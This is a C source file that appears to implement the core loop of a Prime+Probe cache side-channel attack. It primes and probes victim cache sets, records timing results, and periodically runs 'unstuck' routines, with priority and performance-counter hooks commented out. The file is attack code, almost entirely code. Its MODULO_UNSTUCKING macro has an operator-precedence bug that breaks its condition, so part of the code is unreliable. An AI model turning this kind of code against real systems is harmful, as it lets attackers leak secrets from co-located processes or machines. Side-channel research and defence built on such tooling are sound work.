#include "fast.h"
void enable_pmu_mod(void);
void increase_priority(void);
void restore_priority(void);
void flush_all_caches(void);

#define PRIME_PROBE(i,res_it)  PpFullResult_probe(res_it,P(i));

#define PRIME_PROBE_case_f(i,res_it) PRIME_PROBE(i,res_it);
#define PRIME_PROBE_case_frev(i,res_it) P(i)=PRIME_PROBE(i,res_it);
void static __frev_attack_itt(PpFullResult_t* fres_it,size_t i)  PP_ALWAYS_INLINE;
void static __f_attack_itt(PpFullResult_t* fres_it,size_t i)  PP_ALWAYS_INLINE;
void static __2_attack_itt(PpFullResult_t* fres_it,size_t i)   PP_ALWAYS_INLINE;
void static __frev_p_attack_itt(PpFullResult_t* fres_it,size_t i)  PP_ALWAYS_INLINE;
void static __f_p_attack_itt(PpFullResult_t* fres_it,size_t i)  PP_ALWAYS_INLINE;

inline static void __f_attack_itt(PpFullResult_t* fres_it,size_t i) {
   register size_t reg_victim_count=VICTIM_COUNT;
   register PpPrime_t** p=&P(i%reg_victim_count);
   PpFullResult_probe(fres_it,*p);
}
inline static void __2_attack_itt(PpFullResult_t* fres_it,size_t i) {
    register size_t reg_victim_count=VICTIM_COUNT;
    register PpPrime_t** p=&P(i%reg_victim_count);
    *p=PpPrime_probe(*p,-1);
    PpFullResult_transfer(fres_it,p);
}
inline static void __frev_attack_itt(PpFullResult_t* fres_it,size_t i){
    register size_t reg_victim_count=VICTIM_COUNT;
    register PpPrime_t** p=&P(i%reg_victim_count);
    *p=PpFullResult_probe(fres_it,*p);
}

inline static void __frev_p_attack_itt(PpFullResult_t* fres_it,size_t i){
    register size_t reg_victim_count=VICTIM_COUNT;
    register PpPrime_t** p=&P(i%reg_victim_count);
    register PpPrime_t* temp_p=*p;
    temp_p=PpFullResult_probe(fres_it,temp_p);
    *p=PpPrime_prime_fast_worried(temp_p);
}
inline static void __f_p_attack_itt(PpFullResult_t* fres_it,size_t i) {
   register size_t reg_victim_count=VICTIM_COUNT;
   register PpPrime_t** p=&P(i%reg_victim_count);
   register PpPrime_t* temp_p=*p;
   temp_p=PpFullResult_probe(fres_it,temp_p);
   PpPrime_prime_fast_worried( temp_p);
   *p=temp_p;
}
extern int ATTACK_CACHE_UNSTUCKING;
//#define MODULO_ATTACK_CACHE_FLUSH(i) if(ATTACK_CACHE_UNSTUCKING>0&&i%ATTACK_CACHE_UNSTUCKING==0)victim_unstuck_mod();
extern int VICTIM_CACHE_UNSTUCKING;
#define MODULO_UNSTRUCK(i) if(VICTIM_CACHE_UNSTUCKING>0&&i%VICTIM_CACHE_UNSTUCKING==0)attack_unstuck();

#define MODULO_UNSTUCKING(i,modulo,func) if(modulo>0 && i&modulo==0)func();

#define PRIME_LOOP_(func)\
        while(i<res_size){\
                  func(res_it,i);\
                  i++;\
                  res_it=&res_array[i];\
                  if(*early_finish_vol)break;\
                  MODULO_UNSTUCKING(i,VICTIM_CACHE_UNSTUCKING,victim_unstuck);\
                  MODULO_UNSTUCKING(i,ATTACK_CACHE_UNSTUCKING,attack_unstuck);\
                  /*if(i%CACHE_UNSTUCKING==0)flush_all_caches();*/\
        }

PP_CACHE_ALIGNED size_t __frev_attack_loop(PpFullResult_t* res_array,size_t res_size,bool prime,
volatile bool* early_finish_vol){
    register size_t i=0;
    register PpFullResult_t* res_it;
    res_it=res_array;
    if(prime){
        PRIME_LOOP_(__frev_p_attack_itt);
    }else{
        PRIME_LOOP_(__frev_attack_itt);
    }
    return i;
}

PP_CACHE_ALIGNED size_t __f_attack_loop(PpFullResult_t* res_array,size_t res_size,bool prime,
volatile bool* early_finish_vol){
    register size_t i=0;
    register PpFullResult_t* res_it;
    res_it=res_array;
    if(prime){
        PRIME_LOOP_(__f_p_attack_itt);
    }else{
        PRIME_LOOP_(__f_attack_itt);
    }
    return i;
}

//chained array can be quieter cache-wise
//early finish -> pointer that can be set externally to true to stop the attack early when set
//revserse -> at
PP_CACHE_ALIGNED int full_attack_loop(PpFullResult_t* res_array,size_t res_size,bool reverse,
    bool prime,bool* early_finish){
    //increase_priority();
    //enable_pmu_mod();
    PP_TIMING_INIT();
    bool always_false=false;
    early_finish=(early_finish!=NULL)?early_finish:&always_false;
    volatile bool* early_finish_vol=early_finish;
    //first res pointer
    size_t i;
    //priming
    for(i=0;i<VICTIM_COUNT;i++){
        PRIME_PRIME(i);
    }
    //flush_all_caches();
    if(reverse){
        i=__frev_attack_loop(res_array,res_size,prime,early_finish_vol);
    }else{
        i=__f_attack_loop(res_array,res_size,prime,early_finish_vol);
    }
    asm volatile("full_attack_core_end:");
    return i;
}